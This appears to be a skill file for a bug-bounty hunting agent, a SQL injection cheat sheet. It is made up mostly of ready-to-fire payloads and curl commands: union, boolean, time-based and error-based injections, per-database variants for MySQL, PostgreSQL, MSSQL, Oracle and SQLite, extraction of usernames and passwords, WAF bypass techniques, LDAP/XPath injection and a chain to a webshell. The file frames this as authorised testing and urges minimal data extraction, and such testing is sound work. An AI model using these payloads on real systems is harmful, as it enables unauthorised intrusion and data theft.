---
name: hunt-sqli
description: SQL injection — error-based, blind, union, time-based, WAF bypass. Must demonstrate data extraction or impact.
---

# SQLI HUNTING — 3 BULLETS MAX

**Core:** SQL syntax injected by attacker is interpreted by database.

## DIFFERENTIAL
```bash
# Normal
curl -s "https://target.com/api/users?id=1"
# Error trigger
curl -s "https://target.com/api/users?id=1'"
# Boolean true (should match baseline)
curl -s "https://target.com/api/users?id=1'+AND+1=1--"
# Boolean false (should differ)
curl -s "https://target.com/api/users?id=1'+AND+1=0--"
```

## PAYLOADS
```
Detection: ' OR '1'='1  ' OR 1=1--  ' UNION SELECT NULL--
Union: ' UNION SELECT username,password FROM users--
Blind: ' AND SLEEP(5)--  ' AND IF(1=1,SLEEP(5),0)--
Error: ' AND extractvalue(1,concat(0x7e,(SELECT version()),0x7e))--
WAF: /*!50000SELECT*/  SE/**/LECT  SeLeCt  %27 OR %271%27=%271
```

## DATA EXTRACTION
```bash
curl -s "https://target.com/api/users?id=' UNION SELECT @@version,NULL,NULL--"
curl -s "https://target.com/api/users?id=' UNION SELECT table_name,NULL FROM information_schema.tables--"
curl -s "https://target.com/api/users?id=' UNION SELECT username,password FROM users--"
```

## CHAINS
```
SQLi read → data breach → High
SQLi write → data manipulation → Critical
SQLi INTO OUTFILE → webshell → RCE → Critical
```

## PER-DBMS PAYLOADS (the section above is MySQL-only — match the engine first)

Fingerprint before firing: error strings, `version()` equivalents, comment styles (`-- ` needs a trailing space in MySQL, `#` is MySQL-only, PostgreSQL/Oracle want `--`).

```
PostgreSQL:  ' AND pg_sleep(5)--            version: version()
             ' UNION SELECT current_database(),version()--
             Stacked: '; SELECT pg_sleep(5)--   (many drivers allow it)
             COPY/program: only via stacked queries + superuser — claim carefully
MSSQL:       ' WAITFOR DELAY '0:0:5'--      version: @@VERSION
             ' UNION SELECT DB_NAME(),@@VERSION--
             xp_cmdshell needs stacked + sysadmin; error: ' AND 1=CONVERT(int,@@VERSION)--
Oracle:      ' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)=1--   (blind timing)
             ' UNION SELECT banner,NULL FROM v$version--
SQLite:      ' AND (SELECT 1 FROM (SELECT sleep... -- no sleep(): use heavy queries
             (LIKE/RANDOMBLOB timing), sqlite_version()
```

## BLIND EXTRACTION DISCIPLINE
- Boolean oracle first (true/false pair that tracks your condition), timing only when no boolean channel exists — timing is noisy and slow; confirm with 3 repetitions and a control.
- Extract schema before data, one character class at a time (charset narrowing with `<`/`>` comparisons beats per-character equality).
- Prove impact with the *minimum* data: version + one row of a sensitive table's structure, not a dump. Programs pay for demonstrated access, and mass extraction can violate program rules.

## ORM & FRAMEWORK SEAMS
- ORMs block value injection but leak *operator* injection: Sequelize/Prisma/Django `__gt`/`__contains`/`where` objects built from request JSON (`{"where":{"id":{"gt":0}}}`), Rails strong-params bypass via nested hashes, TypeORM `find({ where: req.query })`.
- Sort/order parameters: `ORDER BY` column names can't be bound parameters — `?sort=(CASE WHEN (SELECT ...) THEN id ELSE name END)` is a blind oracle hiding in list endpoints.
- Raw-query escape hatches: `knex.raw`, `sequelize.query`, Django `.extra()`/`.raw()`, Prisma `$queryRawUnsafe` with template concatenation — grep for them in any source-available program.
- LIKE wildcards: `%`/`_` in search = data oracle over time and a DoS seam; ESCAPE handling differences between app filter and DB.

## SECOND-ORDER SQLi
Input stored safely (parameterized INSERT) then concatenated later into an admin/report/export query. Candidates: usernames, display names, addresses, coupon codes — anything displayed back in back-office tooling. Register `a' OR '1'='1` -shaped *profile data* on your own account and exercise every flow that reads it (search, export, invoice, admin lookup).

## LDAP / XPATH INJECTION (directory & XML query siblings)
```
LDAP:  user=*  pass=*            -> first-entry auth bypass in naive filters
       (&(uid=USER)(pass=PASS)) with USER = admin)(|(uid=*  breaks the filter tree
       Blind: (uid=admin)(|(password=A*)  style prefix oracles where attrs are compared
XPath: ' or '1'='1   /  ' or count(parent::*[position()=1])=1 or '  in XML-backed auth/config lookups
```
Same differential discipline: a true/false pair tracking your operator, not the value.

## WAF BYPASS ORDER OF ESCALATION
Case/whitespace variants -> inline comments (`/**/`, MySQL versioned `/*!50000...*/`) -> encoding (double URL, Unicode) -> equivalent syntax (`&&`/`||`, `LIKE`/`REGEXP`, char()/concat assembly) -> change the *channel* (JSON body vs querystring vs header parsers often sit behind different WAF rules).
